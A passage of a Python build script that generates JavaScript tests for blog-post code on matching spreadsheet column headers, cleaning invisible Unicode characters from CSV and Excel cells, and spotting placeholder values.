    "sign_up_date": "sign up date", "SIGNUP DATE": "signup date", "MRR ($)": "mrr", "Téléphone": "telephone",
    "E-Mail-Adresse": "e mail adresse", "Order #": "order", "\uFF92\uFF70\uFF99\uFF71\uFF84\uFF9E\uFF9A\uFF7D": "メールアドレス",
    "\uFF71\uFF84\uFF9E\uFF9A\uFF7D": "アドレス", "電話番号": "電話番号", "\uFF25メール": "eメール",
  };
  for (const [input, want] of Object.entries(cases)) assert.strictEqual(normalizeHeader(input), want, JSON.stringify(input));
  assert.strictEqual(normalizeHeader(null), "");
  assert.strictEqual(normalizeHeader(undefined), "");
  assert.strictEqual(normalizeHeader(2024), "2024");
  assert.strictEqual(normalizeHeader(" - "), "");
  assert.deepStrictEqual(words("Plans"), ["plan"]);
  assert.deepStrictEqual(words("Email Addresses"), ["email", "address"]);
  assert.deepStrictEqual(words("Address"), ["address"]);
  assert.deepStrictEqual(words("Bus"), ["bus"]);
  assert.deepStrictEqual(words("Boxes Sales"), ["box", "sale"]);
  assert.strictEqual("\uFEFF Email\u00A0".trim(), "Email"); // trim() already removes these at the ends
  assert.strictEqual(headerKey("Customer_Names"), "customer name");
});
ok("map: oneEditApart", () => {
  for (const [a, b] of [["emial", "email"], ["compnay", "company"], ["emails", "email"], ["phne", "phone"], ["email", "emaik"], ["xemail", "email"]])
    assert(oneEditApart(a, b) && oneEditApart(b, a), a + "/" + b);
  for (const [a, b] of [["email", "email"], ["email", "mail ad"], ["email", "eamil x"], ["phone", "phoen1"], ["mrr", "a"], ["", "ab"], ["abcd", "badc"]])
    assert(!oneEditApart(a, b) && !oneEditApart(b, a), a + "/" + b);
  assert(oneEditApart("", "a"));
});
ok("map: compareNames scores", () => {
  const score = (h, n) => compareNames(h, n)?.score ?? null;
  assert.strictEqual(score("E-mail", "email"), 1);
  assert.strictEqual(score("E-Mail-Adresse", "email adresse"), 1);
  assert.strictEqual(score("Address email", "email address"), 0.95);
  assert.strictEqual(score("Primary email", "email"), 0.7);
  assert.strictEqual(Math.round(score("Signup date (UTC)", "signup date") * 1000), 767);
  assert.strictEqual(Math.round(score("Email opt-in", "email") * 1000), 633);
  assert.strictEqual(score("Emial", "email"), 0.6);
  assert.strictEqual(score("ARR", "mrr"), null);       // too short for the spelling rule
  assert.strictEqual(score("Mail", "main"), null);
  assert.strictEqual(score("Mailing address", "mail"), null);
  assert.strictEqual(score("Mailing address", "email address"), null);
  assert.strictEqual(score("", "email"), null);
  assert.strictEqual(score("顧客メールアドレス", "メールアドレス"), null); // no spaces between Japanese words
  assert.strictEqual(compareNames("Mail", "mail").why, 'same as "mail"');
});
ok("map: decision table", () => {
  const table = %%MAP_TABLE_JSON%%;
  for (const [headers, samples, want] of table) assert.deepStrictEqual(run(headers, samples ?? undefined), want, JSON.stringify(headers));
});
ok("map: reasons for unused columns", () => {
  const why = (headers, samples) => mapColumns(headers, FIELDS, { samples }).unmatched.map((u) => u.why);
  assert.deepStrictEqual(why(["Name", "Email", "E-mail"]), ["also matches Email, which column B already fills"]);
  assert.deepStrictEqual(why(["Name", "Email opt-in"], [[], ["yes", "no"]]), ["matched by name, but only 0 of 2 values look like Email"]);
  assert.deepStrictEqual(why(["Name", "Contact", "Backup contact"], [[], ["a@b.co"], ["c@d.co"]]),
    ["values look like Email, but so do other columns", "values look like Email, but so do other columns"]);
  assert.deepStrictEqual(why(["Name", "Email", "", "ARR"]), ["empty header", "no field has this name"]);
  assert.deepStrictEqual(mapColumns(["Name", "Email", "E-mail"], FIELDS).byField.email.doubts, ["column C matches too"]);
  assert.deepStrictEqual(mapColumns(["First name", "Last name", "Email"], FIELDS).byField.name.doubts, ["weak name match", "column B matches too"]);
  assert.deepStrictEqual(mapColumns(["Emial"], FIELDS).byField.email.doubts, ["weak name match"]);
  assert.deepStrictEqual(mapColumns(["Contact"], FIELDS, { samples: [["a@b.co"]] }).byField.email.doubts, ["matched by its values, not its name"]);
});
ok("map: value thresholds (9 in 10 passes, 5 in 10 is used but flagged, fewer is rejected)", () => {
  const emails = (good) => Array.from({ length: 10 }, (_, i) => (i < good ? `u${i}@example.com` : "n/a"));
  const email = (good) => mapColumns(["Name", "Email"], FIELDS, { samples: [[], emails(good)] }).byField.email;
  assert.strictEqual(email(10).sure, true);
  assert.strictEqual(email(9).sure, true);
  assert.deepStrictEqual(email(8).doubts, ["only 8 of 10 values look like Email"]);
  assert.deepStrictEqual(email(5).doubts, ["only 5 of 10 values look like Email"]);
  assert.strictEqual(email(4), null);
  // Blank cells do not count; a column with only blanks is not checked at all.
  assert.strictEqual(mapColumns(["Name", "Email"], FIELDS, { samples: [[], ["", null, undefined, "  "]] }).byField.email.sure, true);
  // Matching by values alone needs 9 in 10 too.
  assert.strictEqual(mapColumns(["Contact"], FIELDS, { samples: [emails(9)] }).byField.email.header, "Contact");
  assert.strictEqual(mapColumns(["Contact"], FIELDS, { samples: [emails(8)] }).byField.email, null);
  // Numbers typed in Excel count as numbers.
  assert.strictEqual(mapColumns(["MRR"], FIELDS, { samples: [[49, "1,234.50", "€ 99", "(12)"]] }).byField.mrr.sure, true);
});
ok("map: remembered choices", () => {
  const headers = ["Kunde", "Kontakt"];
  const first = mapColumns(headers, FIELDS);
  assert.deepStrictEqual(summary(first), { mapped: {}, unmatched: ["Kunde", "Kontakt"], missing: ["name", "email"], sure: false });
  // The user picks the fields on the mapping screen; your code builds the same shape as byField.
  const confirmed = { name: { column: 0 }, email: { column: 1 }, company: null };
  const remembered = rememberMapping({}, headers, confirmed);
  assert.deepStrictEqual(remembered, { kunde: "name", kontakt: "email" });
  assert.deepStrictEqual(summary(mapColumns([" KUNDE ", "Kontakt", "Firma"], FIELDS, { remembered })),
    { mapped: { name: " KUNDE ", email: "Kontakt" }, unmatched: ["Firma"], missing: [], sure: true });
  // A remembered choice is still rejected when the values contradict it.
  assert.strictEqual(mapColumns(["Kontakt", "Name"], FIELDS, { remembered, samples: [["030 1234"], []] }).byField.email, null);
  assert.deepStrictEqual(JSON.parse(JSON.stringify(remembered)), remembered); // plain JSON, safe for localStorage
});
ok("map: blank headers are never remembered", () => {
  const remembered = rememberMapping({}, ["Name", "", " - "], { name: { column: 0 }, email: { column: 1 }, phone: { column: 2 } });
  assert.deepStrictEqual(remembered, { name: "name" });
  const r = mapColumns(["Name", ""], FIELDS, { remembered: { "": "email" } });
  assert.strictEqual(r.byField.email, null);
});
ok("map: no two names of different fields collide after normalizing", () => {
  const owner = new Map();
  for (const f of FIELDS) for (const n of [f.key, f.label, ...f.aliases]) {
    const k = headerKey(n);
    assert(!owner.has(k) || owner.get(k) === f.key, n);
    owner.set(k, f.key);
  }
});
ok("map: a one-word alias like name also matches longer headers", () => {
  const withoutCompany = FIELDS.filter((f) => f.key !== "company");
  const m = mapColumns(["Company name", "Email"], withoutCompany).byField.name;
  assert.deepStrictEqual([m.header, m.sure, m.why, m.doubts], ["Company name", false, 'contains "name"', ["weak name match"]]);
  // Values can confirm a partial name.
  assert.strictEqual(mapColumns(["Emial"], FIELDS, { samples: [["a@b.co"]] }).byField.email.sure, true);
});
ok("map: suggestMapping and applyMapping", () => {
  const rows = [
    ["Customer export"], [],
    ["\uFEFFCustomer name", "E-Mail", "Plan", "Monthly revenue"],
    ["Yui Tanaka", "yui@example.jp", "Pro", "49"],
    ["Ken Mori", "ken@example.com"],
    undefined,
  ];
  const result = suggestMapping(rows, 2);
  assert.deepStrictEqual(summary(result), { mapped: { name: "\uFEFFCustomer name", email: "E-Mail", mrr: "Monthly revenue" }, unmatched: ["Plan"], missing: [], sure: true });
  assert.deepStrictEqual(applyMapping(rows, 2, result.byField), [
    { name: "Yui Tanaka", email: "yui@example.jp", mrr: "49" },
    { name: "Ken Mori", email: "ken@example.com", mrr: "" },
  ]);
  assert.deepStrictEqual(applyMapping([["Email", "Plan"], [" ", "Pro"], [], undefined], 0, { email: { column: 0 } }), []);
  assert.deepStrictEqual(summary(suggestMapping([], 0)), { mapped: {}, unmatched: [], missing: ["name", "email"], sure: false });
  // Only the first 50 data rows are checked.
  const many = [["Name", "Email"], ...Array.from({ length: 50 }, () => ["a", "a@b.co"]), ...Array.from({ length: 100 }, () => ["b", "x"])];
  assert.strictEqual(suggestMapping(many, 0).byField.email.sure, true);
});
ok("map: no invisible characters in the snippets", () => {
  for (const s of %%MAP_ALL_JSON%%) assert(!/[\u00A0\u200B-\u200F\u2028\u2029\uFEFF]/.test(s));
});
}
"""
MAP_TABLE = [
  [["Name", "E-mail", "Company", "MRR"], None, {"mapped": {"name": "Name", "email": "E-mail", "company": "Company", "mrr": "MRR"}, "unmatched": [], "missing": [], "sure": True}],
  [["Customer name", "Email address", "Organisation", "Monthly revenue"], None, {"mapped": {"name": "Customer name", "email": "Email address", "company": "Organisation", "mrr": "Monthly revenue"}, "unmatched": [], "missing": [], "sure": True}],
  [["\uFF2E\uFF41\uFF4D\uFF45", "\uFEFFE-Mail-Adresse", "Téléphone"], None, {"mapped": {"name": "\uFF2E\uFF41\uFF4D\uFF45", "email": "\uFEFFE-Mail-Adresse", "phone": "Téléphone"}, "unmatched": [], "missing": [], "sure": True}],
  [["名前", "\uFF92\uFF70\uFF99\uFF71\uFF84\uFF9E\uFF9A\uFF7D", "電話番号"], None, {"mapped": {"name": "名前", "email": "\uFF92\uFF70\uFF99\uFF71\uFF84\uFF9E\uFF9A\uFF7D", "phone": "電話番号"}, "unmatched": [], "missing": [], "sure": True}],
  [["Name", "Primary email", "Phone number (mobile)"], None, {"mapped": {"name": "Name", "email": "Primary email?", "phone": "Phone number (mobile)?"}, "unmatched": [], "missing": [], "sure": False}],
  [["Name", "Primary email"], [["Yui"], ["yui@example.jp"]], {"mapped": {"name": "Name", "email": "Primary email"}, "unmatched": [], "missing": [], "sure": True}],
  [["File name", "Email verified"], None, {"mapped": {"name": "File name?", "email": "Email verified?"}, "unmatched": [], "missing": [], "sure": False}],
  [["Name", "Name", "Email"], None, {"mapped": {"name": "Name?", "email": "Email"}, "unmatched": ["Name"], "missing": [], "sure": False}],
  [["Name", "Email", "Work email"], None, {"mapped": {"name": "Name", "email": "Email"}, "unmatched": ["Work email"], "missing": [], "sure": False}],
  [["Name", "Email", "E-mail"], None, {"mapped": {"name": "Name", "email": "Email?"}, "unmatched": ["E-mail"], "missing": [], "sure": False}],
  [["First name", "Last name", "Email"], None, {"mapped": {"name": "First name?", "email": "Email"}, "unmatched": ["Last name"], "missing": [], "sure": False}],
  [["Company name", "Email"], None, {"mapped": {"email": "Email", "company": "Company name"}, "unmatched": [], "missing": ["name"], "sure": False}],
  [["Name", "Emial", "ARR"], None, {"mapped": {"name": "Name", "email": "Emial?"}, "unmatched": ["ARR"], "missing": [], "sure": False}],
  [["Name", "Mailing address"], None, {"mapped": {"name": "Name"}, "unmatched": ["Mailing address"], "missing": ["email"], "sure": False}],
  [["Name", "Email opt-in"], None, {"mapped": {"name": "Name", "email": "Email opt-in?"}, "unmatched": [], "missing": [], "sure": False}],
  [["Name", "Email opt-in"], [["Yui"], ["yes"]], {"mapped": {"name": "Name"}, "unmatched": ["Email opt-in"], "missing": ["email"], "sure": False}],
  [["Name", "Email", "Email opt-in"], [["Yui"], ["yui@example.jp"], ["yes"]], {"mapped": {"name": "Name", "email": "Email"}, "unmatched": ["Email opt-in"], "missing": [], "sure": True}],
  [["Name", "Contact"], [["Yui"], ["yui@example.jp"]], {"mapped": {"name": "Name", "email": "Contact?"}, "unmatched": [], "missing": [], "sure": False}],
  [["Name", "Contact", "Backup contact"], [["Yui"], ["yui@example.jp"], ["ken@example.com"]], {"mapped": {"name": "Name"}, "unmatched": ["Contact", "Backup contact"], "missing": ["email"], "sure": False}],
  [["Name", "Email", "MRR"], [["Yui"], ["yui@example.jp"], ["n/a", "free"]], {"mapped": {"name": "Name", "email": "Email"}, "unmatched": ["MRR"], "missing": [], "sure": False}],
  [["Name", "顧客メールアドレス"], None, {"mapped": {"name": "Name"}, "unmatched": ["顧客メールアドレス"], "missing": ["email"], "sure": False}],
  [[2024, None, "Email"], None, {"mapped": {"email": "Email"}, "unmatched": ["2024", "null"], "missing": ["name"], "sure": False}],
]
_map_names = ["MAP_NORMALIZE", "MAP_COMPARE", "MAP_FIELDS", "MAP_COLUMNS", "MAP_REMEMBER", "MAP_USE"]
for _k in _map_names:
    MAP_TESTS = MAP_TESTS.replace("%%" + _k + "%%", globals()[_k])
MAP_TESTS = MAP_TESTS.replace("%%MAP_PROBLEM_JSON%%", _json.dumps(MAP_PROBLEM))
MAP_TESTS = MAP_TESTS.replace("%%MAP_TABLE_JSON%%", _json.dumps(MAP_TABLE, ensure_ascii=False))
MAP_TESTS = MAP_TESTS.replace("%%MAP_ALL_JSON%%", _json.dumps([globals()[k] for k in _map_names + ["MAP_PROBLEM"]]))
out += MAP_TESTS

# --- blog/find-invisible-characters-csv-excel-javascript ---
import re as _re, unicodedata as _ud
# The names in NAMES must be the Unicode name or a formal alias of each character.
for _key, _name in _re.findall(r'^  "(\\[a-z]|\\u[0-9A-F]{4})": "([^"]+)",$', INV_FIND, _re.M):
    _ch = {"\\t": "\t", "\\n": "\n", "\\r": "\r"}.get(_key) or chr(int(_key[2:], 16))
    assert _ud.lookup(_name.upper()) == _ch, (_key, _name)
assert len(_re.findall(r'^  "(\\[a-z]|\\u[0-9A-F]{4})": "([^"]+)",$', INV_FIND, _re.M)) == 18
# Facts about categories and names that the post states.
assert all(_ud.category(_c) in ("Cc", "Cf", "Zs", "Zl", "Zp") for _c in "\t\n\r\u00A0\u00AD\u200B\u200C\u200D\u200E\u200F\u2028\u202F\u2060\u3000\uFEFF\u0007")
assert [_ud.category(chr(_c)) for _c in [*range(0x202A, 0x202F), *range(0x2066, 0x206A)]] == ["Cf"] * 9
assert all(_re.search("EMBEDDING|OVERRIDE|ISOLATE|POP DIRECTIONAL", _ud.name(chr(_c))) for _c in [*range(0x202A, 0x202F), *range(0x2066, 0x206A)])
assert [_ud.category(_c) for _c in "\u2800\u3164\uffa0"] == ["So", "Lo", "Lo"]
assert _ud.category("\U000E0067") == "Cf" and _ud.name("\U000E007F") == "CANCEL TAG"
assert _ud.name("\u0430") == "CYRILLIC SMALL LETTER A" and _ud.lookup("ALERT") == "\u0007"
assert _ud.category("\uFE0F") == "Mn" and _ud.name("\uFE0F") == "VARIATION SELECTOR-16"
assert _ud.category("\u0301") == "Mn" and _ud.name("\u0301") == "COMBINING ACUTE ACCENT"
_inv_names = ["INV_PROBLEM", "INV_FIND", "INV_CLEAN", "INV_USE", "INV_EXAMPLE"]
INV_TESTS = r"""
// --- blog/find-invisible-characters-csv-excel-javascript ---
{
%%INV_FIND%%

%%INV_CLEAN%%

%%INV_USE%%

const runLines = (src) => new Function(src.split("\n").filter((l) => /^\S.*;\s*\/\/ /.test(l)).map((l) => "")[0] ?? "");
ok("inv: the problem lines print what the comments say", () => {
  const src = %%INV_PROBLEM_JSON%%;
  const lines = src.split("\n");
  const setup = lines.filter((l) => l.startsWith("const ")).join("\n");
  let checked = 0;
  for (const line of lines) {
    const m = /^(.*?);\s*\/\/ (true|false|\d+)\b/.exec(line);
    if (!m || line.startsWith("const ")) continue;
    const got = new Function(setup + "\nreturn (" + m[1] + ");")();
    assert.strictEqual(String(got), m[2], line);
    checked++;
  }
  assert.strictEqual(checked, 4);
});
ok("inv: HIDDEN finds the named characters and nothing visible", () => {
  for (const ch of Object.keys(NAMES)) assert(isHidden(ch), codeOf(ch));
  for (const ch of ["\u0007", "\u202E", "\u2029", "\u2066", "᠎", "\u0085"]) assert(isHidden(ch), codeOf(ch));
  for (const ch of [" ", "a", "é", "\u0301", "\uFE0F", "\u{1F600}", "あ", "\u0430", "-", "‐"]) assert(!isHidden(ch), codeOf(ch));
  assert.strictEqual(codeOf("\u{1F600}"), "U+1F600");
  assert.strictEqual(nameOf("\u202E"), "invisible character");
  assert.strictEqual(nameOf("\u2003"), "space");
  assert.strictEqual(showHidden("ana@example.com\u200B"), "ana@example.com<U+200B>");
  assert.strictEqual(showHidden("a b\u00A0c"), "a b<U+00A0>c");
  assert.strictEqual(showHidden(null), "");
});
const cc = (value, kind) => { const r = cleanCell(value, kind); return [r.value, r.changes.map((c) => `${c.position}:${c.code}>${JSON.stringify(c.to)}`), r.error]; };
ok("inv: cleanCell ids", () => {
  const E = "contains a space or line break";
  assert.deepStrictEqual(cc("ana@example.com\u200B", "id"), ["ana@example.com", ['15:U+200B>""'], null]);
  assert.deepStrictEqual(cc("\uFEFFana@example.com", "id"), ["ana@example.com", ['0:U+FEFF>""'], null]);
  assert.deepStrictEqual(cc("\u00A0ana@example.com ", "id"), ["ana@example.com", ['0:U+00A0>" "'], null]);
  assert.deepStrictEqual(cc("ana\u00A0@example.com", "id"), ["ana @example.com", ['3:U+00A0>" "'], E]);
  assert.deepStrictEqual(cc("AB\n12", "id"), ["AB\n12", [], E]);
  assert.deepStrictEqual(cc("AB\u202812", "id"), ["AB\n12", ['2:U+2028>"\\n"'], E]);
  assert.deepStrictEqual(cc("AB 125", "id"), ["AB 125", [], E]);
  assert.deepStrictEqual(cc("exam\u00ADple.com", "id"), ["example.com", ['4:U+00AD>""'], null]);
  assert.deepStrictEqual(cc("\uFF21\uFF22\uFF0D\uFF11\uFF12\uFF13", "id"), ["AB-123", ['null:NFKC>"AB-123"'], null]);
  assert.deepStrictEqual(cc("AB\u00B4", "id"), ["AB \u0301", ['null:NFKC>"AB \u0301"'], "contains a character that NFKC turns into a space"]);
  assert.deepStrictEqual(cc("\u3164abc\u2800\uFFA0", "id"), ["abc", ['0:U+3164>""', '4:U+2800>""', '5:U+FFA0>""'], null]);
  assert.deepStrictEqual(cc("\u0661\u0662", "id"), ["\u0661\u0662", [], null]); // NFKC keeps Arabic-Indic digits
  assert.deepStrictEqual(cc("AB‐123", "id"), ["AB‐123", [], null]); // NFKC keeps U+2010
  assert.deepStrictEqual(cc("①", "id"), ["1", ['null:NFKC>"1"'], null]);
  assert.deepStrictEqual(cc("\u200D\u200E\u2060x\u0007", "id"), ["x", ['0:U+200D>""', '1:U+200E>""', '2:U+2060>""', '4:U+0007>""'], null]);
  assert.deepStrictEqual(cc("\u{1F600}\u200B", "id"), ["\u{1F600}", ['1:U+200B>""'], null]); // positions count code points
  assert.deepStrictEqual(cc("\u3000\t", "id"), ["", ['0:U+3000>" "', '1:U+0009>" "'], "contains only invisible characters"]);
  assert.deepStrictEqual(cc("\u200B", "id"), ["", ['0:U+200B>""'], "contains only invisible characters"]);
  assert.deepStrictEqual(cc("   ", "id"), ["", [], null]);
  assert.deepStrictEqual(cc(null, "id"), ["", [], null]);
  assert.deepStrictEqual(cc(undefined, "id"), ["", [], null]);
  assert.deepStrictEqual(cc(12345, "id"), ["12345", [], null]);
});
ok("inv: cleanCell text", () => {
  const family = "\u{1F468}\u200D\u{1F469}\u200D\u{1F467}";
  assert.deepStrictEqual(cc("Ana\u00A0Lima", "text"), ["Ana Lima", ['3:U+00A0>" "'], null]);
  assert.deepStrictEqual(cc(family, "text"), [family, [], null]);
  const scotland = "\u{1F3F4}\u{E0067}\u{E0062}\u{E0073}\u{E0063}\u{E0074}\u{E007F}";
  assert.deepStrictEqual(cc(scotland, "text"), [scotland, [], null]);
  assert.strictEqual([...new Intl.Segmenter().segment(scotland)].length, 1);
  assert.deepStrictEqual(cleanCell(scotland, "id").value, "\u{1F3F4}");
  assert.deepStrictEqual(cc("שלום\u200F 123", "text"), ["שלום\u200F 123", [], null]);
  assert.deepStrictEqual(cc("Line 1\r\nLine 2", "text"), ["Line 1\nLine 2", [], null]);
  assert.deepStrictEqual(cc("Line 1\rLine 2", "text"), ["Line 1\nLine 2", ['6:U+000D>"\\n"'], null]);
  assert.deepStrictEqual(cc("a\tb", "text"), ["a b", ['1:U+0009>" "'], null]);
  assert.deepStrictEqual(cc("  \u3000Yui\u3000 ", "text"), ["Yui", ['2:U+3000>" "', '6:U+3000>" "'], null]);
  assert.deepStrictEqual(cc("x\u0007y\u202Ez", "text"), ["xyz", ['1:U+0007>""', '3:U+202E>""'], null]);
  assert.deepStrictEqual(cc("Ａ① x² ﬁ", "text"), ["Ａ① x² ﬁ", [], null]); // text is not normalized
  assert.deepStrictEqual(cc("Ana  Lima", "text"), ["Ana  Lima", [], null]);
  assert.deepStrictEqual(cc("", "text"), ["", [], null]);
  assert.deepStrictEqual(cc("a\u2028b\u2029c\u0085d", "text"), ["a\nb\nc\nd", ['1:U+2028>"\\n"', '3:U+2029>"\\n"', '5:U+0085>"\\n"'], null]);
  assert.deepStrictEqual(cc("a\vb\fc", "text"), ["a\nb\nc", ['1:U+000B>"\\n"', '3:U+000C>"\\n"'], null]);
  for (const ch of ["\t", "\n", "\r", "\v", "\f", "\u0085", "\u0007"]) assert(/\p{Cc}/u.test(ch));
  for (const ch of ["\u00AD", "\u200B", "\u200C", "\u200D", "\u200E", "\u200F", "\u2060", "\uFEFF", "\u202E", "\u{E0067}"]) assert(/\p{Cf}/u.test(ch));
  for (const ch of ["\u00A0", "\u202F", "\u3000"]) assert(/\p{Zs}/u.test(ch));
  assert(/\p{Zl}/u.test("\u2028") && /\p{Zp}/u.test("\u2029") && /\p{So}/u.test("\u2800") && /\p{Lo}/u.test("\u3164\uFFA0".slice(0, 1)) && /\p{Lo}/u.test("\uFFA0") && /\p{Mn}/u.test("\uFE0F\u0301".slice(0, 1)) && /\p{Mn}/u.test("\u0301"));
  assert.throws(() => cleanCell("x", "email"), /kind must be "id" or "text", got email/);
  assert.throws(() => cleanCell("x"), TypeError);
});
ok("inv: \\s matches exactly what trim() removes, U+0000 to U+FFFF", () => {
  for (let c = 0; c <= 0xFFFF; c++) {
    const ch = String.fromCharCode(c);
    assert.strictEqual(/\s/.test(ch), (ch + "a" + ch).trim() === "a", codeOf(ch));
  }
});
ok("inv: direction controls are removed from text", () => {
  for (const c of [0x202A, 0x202B, 0x202C, 0x202D, 0x202E, 0x2066, 0x2067, 0x2068, 0x2069]) {
    assert.strictEqual(cleanCell("a" + String.fromCharCode(c) + "b", "text").value, "ab");
  }
});
ok("inv: what the post says about joiners and NFKC", () => {
  const seg = new Intl.Segmenter();
  const family = "\u{1F468}\u200D\u{1F469}\u200D\u{1F467}";
  assert.strictEqual([...seg.segment(family)].length, 1);
  assert.strictEqual([...seg.segment(cleanCell(family, "id").value)].length, 3);
  assert.strictEqual("ＡＢ－１２３".normalize("NFKC"), "AB-123");
  assert.strictEqual("①".normalize("NFKC"), "1");
  assert.strictEqual("x²".normalize("NFKC"), "x2");
  assert.strictEqual("ﬁ".normalize("NFKC"), "fi");
  assert.strictEqual("‐".normalize("NFKC"), "‐");
  assert.strictEqual("\u0430" === "a", false);
  assert.strictEqual(cleanCell("\u0430na@example.com", "id").value, "\u0430na@example.com");
  assert.strictEqual(cleanCell("\uFE0F", "text").value, "\uFE0F");
  assert.notStrictEqual(cleanCell("e\u0301", "text").value, "é");
  assert.strictEqual(cleanCell("e\u0301", "text").value.normalize("NFC"), "é");
});
ok("inv: what passes through an ID, and the ASCII check from the post", () => {
  for (const v of ["a\uFE0Fb", "a\uE000b", "a\uD800b"]) {
    const r = cleanCell(v, "id");
    assert.deepStrictEqual([r.value, r.changes, r.error], [v, [], null]);
    assert(!/^[\x21-\x7E]+$/.test(r.value));
  }
  assert(/^[\x21-\x7E]+$/.test(cleanCell("\uFF21\uFF22\uFF0D\uFF11\uFF12\uFF13\u200B", "id").value));
  const end = cleanCell("ab\u00A0", "text");
  assert.deepStrictEqual([end.value, end.changes.map((c) => c.to)], ["ab", [" "]]);
});
ok("inv: the table in the post matches the code", () => {
  const html = require("fs").readFileSync(require("path").join(__dirname, "..", "content", "posts", "find-invisible-characters-csv-excel-javascript.html"), "utf8");
  const rows = [...html.matchAll(/<tr><td>U\+([0-9A-F]{4}) [^<]*<\/td><td>(yes|no)<\/td><td>(yes|no)<\/td><td>(\w+)<\/td><td>([\w ]+)<\/td><td>([\w ]+)<\/td><\/tr>/g)];
  assert.strictEqual(rows.length, 12);
  const effect = (ch, kind) => {
    const r = cleanCell("x" + ch + "x", kind);
    if (r.value === "xx") return "removed";
    if (r.value === "x x") return "space";
    if (r.value === "x\nx") return "line break";
    if (r.value === "x" + ch + "x") return "kept";
    return "?";
  };
  for (const [, hex, trims, ws, nfkc, id, text] of rows) {
    const ch = String.fromCodePoint(parseInt(hex, 16));
    assert.strictEqual(("a" + ch).trim() === "a" && (ch + "a").trim() === "a" ? "yes" : "no", trims, hex);
    assert.strictEqual(/\s/.test(ch) ? "yes" : "no", ws, hex);
    const n = ch.normalize("NFKC");
    assert.strictEqual(n === ch ? "unchanged" : n === " " ? "space" : "?", nfkc, hex);
    assert.strictEqual(effect(ch, "id"), id, hex);
    assert.strictEqual(effect(ch, "text"), text, hex);
  }
});
ok("inv: cleanRows example", () => {
  const got = new Function("cleanRows", %%INV_EXAMPLE_JSON%% + "\nreturn { clean, notes, errors };")(cleanRows);
  const src = %%INV_EXAMPLE_JSON%%;
  assert.strictEqual(got.clean[0].sku, "AB-123");
  assert.strictEqual(got.clean[1].note, "Call\nafter 5");
  assert.deepStrictEqual(got.notes, ["Row 2, sku: normalized to \"AB-123\" (NFKC)", "Row 3, email: removed zero width space (U+200B) at position 16", "Row 3, name: no-break space (U+00A0) at position 4 became a space"]);
  assert.deepStrictEqual(got.errors, ["Row 3, email: same as row 2", "Row 4, sku: contains a space or line break"]);
  // The comments in the post show the same values.
  for (const s of [...got.notes, ...got.errors, "AB-123"]) assert(src.includes(JSON.stringify(s)), s);
  assert(src.includes('// "Call\\nafter 5"'));
  assert.deepStrictEqual(got.clean.map((r) => r.email), ["ana@example.com", "ana@example.com", "ken@example.com"]);
});
ok("inv: cleanRows edge cases", () => {
  const r = cleanRows([{ email: "", sku: "A" }, { email: "", sku: "B" }, {}, { email: "x@y.z\u200B" }, { email: "x@y.z" }], 10);
  assert.deepStrictEqual(r.errors, ["Row 14, email: same as row 13"]);
  assert.deepStrictEqual(r.notes, ["Row 13, email: removed zero width space (U+200B) at position 6"]);
  assert.deepStrictEqual(r.clean[2], { email: "", sku: "", name: "", note: "" });
  assert.deepStrictEqual(cleanRows([{ email: "a@b.c", plan: " Pro\u200B" }]).clean[0], { email: "a@b.c", plan: " Pro\u200B", sku: "", name: "", note: "" });
  assert.deepStrictEqual(cleanRows([]), { clean: [], notes: [], errors: [] });
  assert.strictEqual(describe({ position: 0, code: "U+2028", name: "line separator", to: "\n" }), "line separator (U+2028) at position 1 became a line break");
  // An ID with an internal break is reported as an error and as a note.
  const b = cleanRows([{ email: "a\u2028b@c.d" }]);
  assert.deepStrictEqual([b.notes.length, b.errors], [1, ["Row 2, email: contains a space or line break"]]);
});
ok("inv: SheetJS keeps hidden characters in .xlsx and CSV values", () => {
  const X = require(process.env.XLSX_MODULE || "xlsx");
  const values = ["ana@example.com\u200B", "Ana\u00A0Lima"];
  const wb = X.utils.book_new();
  X.utils.book_append_sheet(wb, X.utils.aoa_to_sheet([["email", "name"], values]), "S");
  const back = X.read(X.write(wb, { type: "buffer", bookType: "xlsx" }), { type: "buffer" });
  assert.deepStrictEqual(X.utils.sheet_to_json(back.Sheets.S, { header: 1 })[1], values);
  const csv = X.read("email,name\n" + values.join(",") + "\n", { type: "string" });
  assert.deepStrictEqual(X.utils.sheet_to_json(csv.Sheets[csv.SheetNames[0]], { header: 1, raw: false })[1], values);
});
ok("inv: no invisible characters in the snippets", () => {
  for (const s of %%INV_ALL_JSON%%) assert(!/[\u00A0\u00AD\u200B-\u200F\u2028\u2029\u202F\u2060\u3000\uFEFF]/.test(s));
});
}
"""
for _k in _inv_names:
    INV_TESTS = INV_TESTS.replace("%%" + _k + "%%", globals()[_k])
    INV_TESTS = INV_TESTS.replace("%%" + _k + "_JSON%%", _json.dumps(globals()[_k]))
INV_TESTS = INV_TESTS.replace("%%INV_ALL_JSON%%", _json.dumps([globals()[k] for k in _inv_names]))
out += INV_TESTS

# --- blog/find-placeholder-values-csv-excel-javascript ---
_ph_names = ["PH_PROBLEM", "PH_STATUS", "PH_CHECK", "PH_EXAMPLE", "PH_SHEETJS"]
_ph_post = open(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "content/posts/find-placeholder-values-csv-excel-javascript.html")).read()
import html as _html
# The status table in the post: first cell holds the input(s) in <code>, last cell the cellStatus result.
_ph_table = []
for _row in _re.findall(r'<tr class="st">(.*?)</tr>', _ph_post, _re.S):
    _cells = _re.findall(r"<td>(.*?)</td>", _row, _re.S)
    _inputs = [_html.unescape(c) for c in _re.findall(r"<code>(.*?)</code>", _cells[0])]
    _ph_table.append([_inputs, _html.unescape(_re.sub(r"<[^>]+>", "", _cells[-1])).strip()])
assert len(_ph_table) >= 8, len(_ph_table)
PH_TESTS = r"""
// --- blog/find-placeholder-values-csv-excel-javascript ---
{
const XLSX = require(process.env.XLSX_MODULE || "xlsx");
%%PH_STATUS%%

%%PH_CHECK%%

%%PH_SHEETJS_CJS%%

ok("ph: the problem lines print what the comments say", () => {
  const lines = %%PH_PROBLEM_JSON%%.split("\n");
  const setup = lines.filter((l) => l.startsWith("const ")).join("\n");
  let checked = 0;
  for (const line of lines) {
    const m = /^(.*?);\s*\/\/ (true|false)$/.exec(line);
    if (!m || line.startsWith("const ")) continue;
    assert.strictEqual(String(new Function(setup + "\nreturn (" + m[1] + ");")()), m[2], line);
    checked++;
  }
  assert.strictEqual(checked, 3);
});
ok("ph: every row of the status table in the post", () => {
  const table = %%PH_TABLE_JSON%%;
  for (const [inputs, want] of table) for (const input of inputs) {
    const value = input === "null" ? null : input === "undefined" ? undefined : input.replace(/^"|"$/g, "");
    assert.strictEqual(cellStatus(value), want, JSON.stringify(input));
  }
});
ok("ph: cellStatus finds placeholders and leaves real values alone", () => {
